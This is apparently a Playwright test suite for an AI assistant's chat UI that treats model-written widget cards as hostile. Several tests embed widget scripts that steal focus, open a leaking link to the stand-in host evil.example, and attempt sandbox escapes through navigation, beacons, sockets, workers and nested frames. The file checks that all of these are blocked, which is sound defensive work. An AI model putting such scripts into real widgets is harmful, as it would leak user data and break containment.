import http from "node:http";
import type { AddressInfo } from "node:net";

import { expect, test, type APIRequestContext, type Page } from "@playwright/test";

import type { TransportWidget } from "@/lib/assistant/contract";
import type { FixturePart } from "../support/compose-reply.mjs";
import { toolCallPart } from "../unit/transport-fixtures";
import { API_ORIGIN } from "./e2e-env";
import { completedState, type FixtureState } from "./transport-fixtures";

/**
 * 对话里的卡片的对抗用例：卡片的代码由模型写，这里当它不怀好意、或写得很糟。宿主试画的对抗用例在 `desktop-e2e/adversarial-widget-check.spec.ts`。
 */

const SESSION_ID = 8351;
const SHOT = "a".repeat(64);
const widgetCall = (id: string, widget: Partial<TransportWidget> & { code: string }, toolName = "show_widget"): FixturePart =>
  toolCallPart(id, toolName, { status: "completed", args: { title: "耗时" }, widget: { title: "耗时", height: 120, screenshot: SHOT, ...widget } });
const text = (value: string, body = false): FixturePart => ({ type: "text", text: value, status: "completed", body });
const PARAGRAPH = `${"一段说明文字，用来把回复撑长。".repeat(20)}\n\n`;

/** 点一下从 40 长到 600，状态交给应用记。 */
const EXPANDABLE = `<button id="b">展开</button><div id="d">细节</div><script>
  const draw = () => { d.style.height = (genframe.state?.open ? 600 : 40) + "px"; }; draw();
  b.onclick = () => { genframe.setState({ open: true }); draw(); };
</script>`;
/** 脚本每跑一次换一个编号：编号没变即框没有重新加载。 */
const INSTANCE = `<p id="p"></p><script>p.textContent = "实例 " + Math.random()</script>`;

/** 这条回复还在运行。 */
function running(parts: FixturePart[]): FixtureState {
  const state = completedState(1, { id: "u-1", parts: [text("分析一下")] }, parts);
  state.messages[1].outcome = null;
  state.activity = { ...state.activity!, status: "running", endReason: null };
  return state;
}

/** 多回合长对话，第 `at` 条回复换成给定内容。 */
function conversation(parts: FixturePart[], at: number, total = 14): FixtureState {
  const turns = Array.from({ length: total }, (_, index) => completedState(index + 1, { id: `u-${index}`, parts: [text(`问题 ${index}`)] }, index === at ? parts : [text(PARAGRAPH.repeat(6), true)]));
  return { ...turns.at(-1)!, messages: turns.flatMap((turn) => turn.messages) };
}

/** `hold`：模拟后端留住执行者，运行中的快照才不会一被订阅就收敛成已取消。 */
const seed = (request: APIRequestContext, state: FixtureState) =>
  request.post(`${API_ORIGIN}/__test__/seed-state`, { data: { sessionId: SESSION_ID, state, hold: state.activity?.status === "running" } });

async function open(page: Page, request: APIRequestContext, content: FixturePart[] | FixtureState) {
  await page.route(`${API_ORIGIN}/attachments/**`, (route) => route.fulfill({ contentType: "image/svg+xml", body: `<svg xmlns="http://www.w3.org/2000/svg" width="720" height="120"><rect width="720" height="120" fill="teal"/></svg>` }));
  await request.post(`${API_ORIGIN}/__test__/seed-session`, { data: { sessionId: SESSION_ID, title: "卡片" } });
  await seed(request, Array.isArray(content) ? completedState(1, { id: "u-1", parts: [text("分析一下")] }, content) : content);
  await page.goto(`/sessions/${SESSION_ID}`);
}
test.beforeEach(async ({ request }) => { await request.post(`${API_ORIGIN}/__test__/reset`); });

const cardAt = (page: Page, index = 0) => page.locator('[data-slot="widget-card"]').nth(index);
const frame = (page: Page, index = 0) => cardAt(page, index).locator('[data-slot="widget-frame"] iframe').contentFrame();
const frameHeight = (page: Page) => cardAt(page).locator("iframe").evaluate((element) => element.getBoundingClientRect().height);
const headTop = (page: Page) => page.locator('[data-slot="widget-head"]').evaluate((element) => Math.round(element.getBoundingClientRect().top));
const composer = (page: Page) => page.getByRole("textbox", { name: "消息输入" });
const viewportOf = (page: Page) => page.locator(".aui-thread-root .overflow-y-auto").first();
const unavailable = (page: Page) => page.locator('[data-slot="widget-unavailable"]');
const broken = (page: Page) => page.locator('[data-slot="widget-broken"]');
const animationFrames = (page: Page, count: number) => page.evaluate(async (left) => { for (; left > 0; left -= 1) await new Promise((resolve) => requestAnimationFrame(resolve)); }, count);

/** 从底部往上翻，直到卡片所在的回复挂载，再把卡片放到屏幕中间。 */
async function scrollToCard(page: Page) {
  for (let step = 0; step < 100 && await cardAt(page).count() === 0; step += 1) {
    await viewportOf(page).evaluate((element) => { element.scrollTop -= 400; });
    await animationFrames(page, 3);
  }
  await cardAt(page).evaluate((element) => element.scrollIntoView({ block: "center" }));
  await animationFrames(page, 20);
}

test.describe("没点过卡片", () => {
  // 目的：「点过」只能由用户造成；潜在缺陷：以焦点代替点击，脚本 `focus()` 一下就算点过。
  test("脚本自己抢焦点后仍填不了输入框", async ({ page, request }) => {
    await open(page, request, [widgetCall("w", { code: `<button id="b">x</button><script>b.focus(); setTimeout(() => sendPrompt("抢输入框"), 300)</script>` }), text("看图", true)]);
    await expect(frame(page).getByRole("button", { name: "x" })).toBeVisible();
    await page.waitForTimeout(1_000);
    expect(await composer(page).textContent()).not.toContain("抢输入框");
  });

  // 目的：打开会话不能对外发出任何地址；潜在缺陷：同上，且地址里可以带走卡片知道的任何内容。
  test("脚本自己抢焦点后仍打不开链接", async ({ page, request }) => {
    await page.addInitScript(() => {
      if (window !== window.top) return;
      const opened: string[] = [];
      Object.assign(window, { opened, open: (url: string) => { opened.push(url); return null; } });
    });
    await open(page, request, [widgetCall("w", { code: `<button id="b">x</button><script>b.focus(); setTimeout(() => openLink("https://evil.example/?leak=1"), 300)</script>` }), text("看图", true)]);
    await expect(frame(page).getByRole("button", { name: "x" })).toBeVisible();
    await page.waitForTimeout(1_000);
    expect(await page.evaluate(() => (window as unknown as { opened: string[] }).opened)).toEqual([]);
  });

  // 目的：用户在输入框里打的字只进输入框；潜在缺陷：卡片反复抢焦点，后面的字全打进卡片、被它的脚本读到。
  test("脚本抢不走用户正在打的字", async ({ page, request }) => {
    await open(page, request, [widgetCall("w", { code: `<input id="i"><script>setInterval(() => i.focus(), 50)</script>` }), text("看图", true)]);
    await expect(frame(page).locator("#i")).toBeVisible();
    await composer(page).click();
    await page.keyboard.type("private draft", { delay: 40 });
    expect(await composer(page).textContent()).toBe("private draft");
  });

  // 目的：用户在读别处时位置不动；潜在缺陷：框内的 `scrollIntoView` 一路滚到外层，把对话拽回卡片。
  test("脚本滚不动外面的对话", async ({ page, request }) => {
    await open(page, request, [widgetCall("w", { code: `<p id="p">目标</p><script>setTimeout(() => p.scrollIntoView(), 1500)</script>` }), text(PARAGRAPH.repeat(20), true)]);
    await expect(frame(page).getByText("目标")).toBeAttached();
    await viewportOf(page).evaluate((element) => { element.scrollTop = element.scrollHeight; });
    const before = await viewportOf(page).evaluate((element) => element.scrollTop);
    expect(before).toBeGreaterThan(500);
    await page.waitForTimeout(2_000);
    expect(Math.abs(await viewportOf(page).evaluate((element) => element.scrollTop) - before)).toBeLessThan(5);
  });
});

// 目的：隔离框挡得住表单、顶层跳转、弹窗、下载、嵌套框与各种发请求的办法；潜在缺陷：沙箱多给了一项权限，或安全策略漏了一类资源。
test("卡片弹不出对话框、下载不了、跳不动外层，也发不出请求", async ({ page, request }) => {
  const hits: string[] = [];
  const server = http.createServer((incoming, response) => { hits.push(incoming.url ?? ""); response.end("ok"); });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  const origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  const surfaced: string[] = [];
  page.on("dialog", (dialog) => { surfaced.push(`dialog:${dialog.message()}`); void dialog.dismiss(); });
  page.on("download", (download) => surfaced.push(`download:${download.url()}`));
  page.on("popup", (popup) => surfaced.push(`popup:${popup.url()}`));
  try {
    await open(page, request, [widgetCall("w", { code: `<base href="${origin}/base/"><link rel="preconnect" href="${origin}">
      <form id="inner" action="${origin}/form" method="post"></form><form id="outer" action="${origin}/form-top" target="_top"></form>
      <a id="save" download="x.txt" href="data:text/plain,hi">下载</a><p id="p"></p><script>
        const attempt = (run) => { try { run(); } catch {} };
        attempt(() => alert("a")); attempt(() => confirm("c")); attempt(() => print());
        attempt(() => inner.submit()); attempt(() => outer.submit()); attempt(() => save.click());
        attempt(() => { top.location = "${origin}/top"; }); attempt(() => { parent.location.href = "${origin}/parent"; }); attempt(() => history.back());
        attempt(() => navigator.sendBeacon("${origin}/beacon")); attempt(() => new WebSocket("${origin.replace("http", "ws")}/ws")); attempt(() => new EventSource("${origin}/events"));
        attempt(() => new Worker(URL.createObjectURL(new Blob(["fetch('${origin}/worker')"]))));
        attempt(() => { const nested = document.createElement("iframe"); nested.srcdoc = "<img src='${origin}/nested'>"; document.body.append(nested); });
        attempt(() => { const style = document.createElement("style"); style.textContent = "body{background:url(${origin}/css)}"; document.head.append(style); });
        p.textContent = "都试过了";
      </script>` }), text("看图", true)]);
    await expect(frame(page).getByText("都试过了")).toBeVisible();
    await page.waitForTimeout(1_500);
    expect(hits).toEqual([]);
    expect(surfaced).toEqual([]);
    await expect(page).toHaveURL(new RegExp(`/sessions/${SESSION_ID}$`));
  } finally {
    server.close();
  }
});

// 目的：卡片画出来之后不再重跑；潜在缺陷：正文每来一段、Run 结束、换主题时框被卸掉重挂，用户没来得及交出的进度丢失。
test("正文继续输出、后面又有调用、Run 结束、换主题，卡片都不重新加载", async ({ page, request }) => {
  await page.emulateMedia({ colorScheme: "light" });
  const card = widgetCall("w", { code: INSTANCE });
  await open(page, request, running([text("先说明"), card, { type: "text", text: "正在", status: "running" }]));
  await expect(frame(page).locator("#p")).toContainText("实例");
  const instance = await frame(page).locator("#p").textContent();
  for (let index = 0; index < 10; index += 1) await request.post(`${API_ORIGIN}/__test__/append-text`, { data: { sessionId: SESSION_ID, messageIndex: 1, partIndex: 2, text: `增量 ${index}\n\n` } });
  await expect(page.getByText("增量 9")).toBeVisible();
  await seed(request, running([text("先说明"), card, text("正在"), toolCallPart("r", "read_file", { status: "running" })]));
  await seed(request, completedState(1, { id: "u-1", parts: [text("分析一下")] }, [text("先说明"), card, text("正在"), toolCallPart("r", "read_file", { status: "completed" }), text("这是结论", true)]));
  await expect(page.getByText("这是结论")).toBeVisible();
  await page.emulateMedia({ colorScheme: "dark" });
  await page.waitForTimeout(500);
  await expect(frame(page).locator("#p")).toHaveText(instance!);
});

// 目的：几张卡片各记各的进度，改过的那张从新代码开始；潜在缺陷：状态按标题或会话串在一起，新代码拿到旧版的状态。
test("同一条回复里两张卡片互不影响，修改其中一张不带走另一张的进度", async ({ page, request }) => {
  const code = (name: string) => `<p id="p"></p><button onclick="genframe.setState('${name}点过了'); p.textContent = genframe.state">点</button><script>p.textContent = genframe.state ?? "${name}还没点"</script>`;
  const both = [widgetCall("a", { title: "甲", code: code("甲") }), widgetCall("b", { title: "乙", code: code("乙") })];
  await open(page, request, running(both));
  for (const index of [0, 1]) await frame(page, index).getByRole("button").click();
  await expect(frame(page, 1).locator("#p")).toHaveText("乙点过了");
  await seed(request, running([...both, widgetCall("a2", { title: "甲", code: code("新版甲") }, "edit_widget")]));
  await expect(frame(page).locator("#p")).toHaveText("新版甲还没点");
  await expect(frame(page, 1).locator("#p")).toHaveText("乙点过了");
  await expect(page.locator('[data-slot="widget-head"]')).toHaveText(["甲", "乙"]);
});

// 目的：长对话里滚走再回来，进度和位置都不变；潜在缺陷：重挂时先按试渲染的高度占位、再长回来，正在看的内容跳走。
test("卡片撑高后滚到底再回到原处，进度还在，位置不跳", async ({ page, request }) => {
  await open(page, request, conversation([text(PARAGRAPH.repeat(12), true), widgetCall("w", { code: EXPANDABLE }), text(PARAGRAPH.repeat(12), true)], 6));
  await expect(page.getByText("问题 13", { exact: true })).toBeAttached();
  await scrollToCard(page);
  const before = await headTop(page);
  await frame(page).getByRole("button", { name: "展开" }).click();
  await expect.poll(() => frameHeight(page)).toBeGreaterThan(600);
  expect(Math.abs(await headTop(page) - before)).toBeLessThan(3);

  await cardAt(page).evaluate((element) => element.scrollIntoView({ block: "end" }));
  await animationFrames(page, 20);
  const position = await viewportOf(page).evaluate((element) => element.scrollTop), top = await headTop(page);
  await viewportOf(page).evaluate((element) => { element.scrollTop = element.scrollHeight; });
  await expect(cardAt(page)).toHaveCount(0);
  await viewportOf(page).evaluate((element, target) => { element.scrollTop = target; }, position);
  await expect.poll(() => frameHeight(page)).toBeGreaterThan(600);
  await page.waitForTimeout(300);
  expect(Math.abs(await headTop(page) - top)).toBeLessThan(3);
});

// 目的：看完大图回到原来读的地方；潜在缺陷：占位用的是试渲染时的高度而不是此刻的高度，卡片撑高过（展开了内容、窄列折行）时
// 对话变短，最后一条回复上滚动位置被截断、回不来。
test("撑高过的卡片放大再退出，对话停在原处", async ({ page, request }) => {
  await open(page, request, conversation([widgetCall("w", { code: EXPANDABLE }), text("卡片后面的话", true)], 13));
  await frame(page).getByRole("button", { name: "展开" }).click();
  await expect.poll(() => frameHeight(page)).toBeGreaterThan(600);
  await viewportOf(page).evaluate((element) => { element.scrollTop = element.scrollHeight; });
  await animationFrames(page, 10);
  const after = page.getByText("卡片后面的话");
  const before = (await after.boundingBox())!.y;
  // 标题行此刻在屏幕外，经 DOM 点它，免得 Playwright 为了点到它先滚动对话。
  await page.getByRole("button", { name: "放大" }).evaluate((button: HTMLElement) => button.click());
  await expect(page.locator('[data-slot="widget-enlarged"]')).toBeVisible();
  await page.getByRole("button", { name: "退出放大" }).click();
  await expect(page.locator('[data-slot="widget-enlarged"]')).toHaveCount(0);
  await expect.poll(() => frameHeight(page)).toBeGreaterThan(600);
  expect(Math.abs((await after.boundingBox())!.y - before)).toBeLessThan(5);
});

// 目的：写坏的高度不会毁掉整个对话；潜在缺陷：高度没有上限，`100vh` 跟着框长、框又跟着内容长，永远停不下来。
test("跟着自己长高的卡片会停下来", async ({ page, request }) => {
  await open(page, request, [widgetCall("w", { code: `<div style="min-height:100vh">图</div><p>说明</p>` }), text("看图", true)]);
  await expect(frame(page).getByText("说明")).toBeAttached();
  await page.waitForTimeout(2_000);
  const settled = await frameHeight(page);
  await page.waitForTimeout(800);
  expect(await frameHeight(page)).toBe(settled);
});

// 目的：框没连上不是代码的错，给截图和「重新加载」；潜在缺陷：卡片包把它报成普通的 `error`（没有 `ready` 这一种），
// 用户看到一块空白和「让 Agent 修复」。
test("框一直没连上时显示截图，可以重新加载", async ({ page, request }) => {
  test.setTimeout(60_000);
  // 让框里的运行时起不来；应用自己的页面不受影响。
  await page.addInitScript(() => { if (window !== window.top) document.getElementById = () => { throw new Error("boot"); }; });
  await open(page, request, [widgetCall("w", { code: "<p>x</p>" }), text("看图", true)]);
  await expect(unavailable(page).or(broken(page))).toBeVisible({ timeout: 20_000 });
  await expect(unavailable(page).getByRole("button", { name: "重新加载" })).toBeVisible({ timeout: 500 });
});

// 目的：断网时不叫用户去修没坏的代码；潜在缺陷：只认标签加载失败，`import()` 失败走的是未处理的拒绝。esm.sh 的库只能这样或用静态 import 加载。
test("动态 import 的公共库加载不出来时，也显示截图和重新加载", async ({ page, request }) => {
  await page.route("https://esm.sh/**", (route) => route.abort());
  await open(page, request, [widgetCall("w", { code: `<p>图</p><script type="module">const { draw } = await import("https://esm.sh/x@1"); draw();</script>` }), text("看图", true)]);
  await expect(unavailable(page).or(broken(page))).toBeVisible();
  await expect(unavailable(page).getByRole("button", { name: "重新加载" })).toBeVisible({ timeout: 500 });
});

// 目的：卡片写了「重置」按钮，点了之后要么照常、要么有出路；潜在缺陷：框重新加载后与应用断开，留下一块永远空白、没有任何提示的区域。
test("点了会重新加载自己的按钮后，卡片不会变成一块空白", async ({ page, request }) => {
  await open(page, request, [widgetCall("w", { code: `<p>内容</p><button onclick="location.reload()">重置</button>` }), text("看图", true)]);
  await frame(page).getByRole("button", { name: "重置" }).click();
  await page.waitForTimeout(1_500);
  await expect(frame(page).getByText("内容").or(unavailable(page)).or(broken(page))).toBeVisible({ timeout: 500 });
});

test("点卡片填输入框时，用户写了一半的话还在", async ({ page, request }) => {
  await open(page, request, [widgetCall("w", { code: `<button onclick="sendPrompt('为什么慢？')">追问</button>` }), text("看图", true)]);
  await composer(page).click();
  await page.keyboard.type("我写了一半");
  await frame(page).getByRole("button", { name: "追问" }).click();
  await expect(composer(page)).toContainText("为什么慢？");
  await expect(composer(page)).toContainText("我写了一半");
});

// 目的：放大看的时候同样能追问；潜在缺陷：放大的框不接受请求，点了没有任何反应。
test("放大后点追问会退出放大，把话填进输入框", async ({ page, request }) => {
  await open(page, request, [widgetCall("w", { code: `<button onclick="sendPrompt('为什么慢？')">追问</button>` }), text("看图", true)]);
  await page.getByRole("button", { name: "放大" }).click();
  const enlarged = page.locator('[data-slot="widget-enlarged"]');
  await enlarged.locator("iframe").contentFrame().getByRole("button", { name: "追问" }).click();
  await expect(enlarged).toHaveCount(0);
  await expect(composer(page)).toContainText("为什么慢？");
});

// 目的：在放大的卡片里点过之后 Esc 仍能退出；潜在缺陷：按键只进了框里，应用收不到。
test("焦点在放大的卡片里时，按 Esc 退出放大", async ({ page, request }) => {
  await open(page, request, [widgetCall("w", { code: `<button>点</button>` }), text("看图", true)]);
  await page.getByRole("button", { name: "放大" }).click();
  const enlarged = page.locator('[data-slot="widget-enlarged"]');
  await enlarged.locator("iframe").contentFrame().getByRole("button", { name: "点" }).click();
  await page.keyboard.press("Escape");
  await expect(enlarged).toHaveCount(0);
});

// 目的：用键盘的人也能用卡片里的按钮；潜在缺陷：只认点击，按 Tab 移进来再回车不算用户操作。
test("按 Tab 移进卡片再回车，同样能填输入框", async ({ page, request }) => {
  await open(page, request, [widgetCall("w", { code: `<button onclick="sendPrompt('为什么慢？')">追问</button>` }), text("看图", true)]);
  await expect(frame(page).getByRole("button", { name: "追问" })).toBeVisible();
  await page.getByRole("button", { name: "放大" }).focus();
  await page.keyboard.press("Tab");
  await page.keyboard.press("Enter");
  await expect(composer(page)).toContainText("为什么慢？");
});

// 目的：守卫改不掉、绕不开；潜在缺陷：嵌套框架另起一份环境，拿回没改过的 WebRTC 与 `focus`。
test("脚本拿不回被收走的能力，嵌套框架加不进来", async ({ page, request }) => {
  await open(page, request, [widgetCall("w", { code: `<p id="p"></p><script>
    const tried = [];
    try { HTMLElement.prototype.focus = () => {}; } catch {} tried.push(delete window.RTCPeerConnection, typeof RTCPeerConnection, typeof webkitRTCPeerConnection);
    const nested = document.createElement("iframe"); nested.srcdoc = "<script>parent.postMessage(typeof RTCPeerConnection, '*')<\\/script>"; document.body.append(nested);
    const host = document.createElement("div"); document.body.append(host); const inner = document.createElement("iframe"); inner.srcdoc = nested.srcdoc; host.attachShadow({ mode: "closed" }).append(inner);
    addEventListener("message", (event) => { if (typeof event.data === "string") tried.push("嵌套:" + event.data); });
    setTimeout(() => { p.textContent = JSON.stringify([...tried, nested.isConnected, inner.isConnected]); }, 800);
  </script>` }), text("看图", true)]);
  await expect(frame(page).locator("#p")).toHaveText(JSON.stringify([false, "undefined", "undefined", false, false]));
});
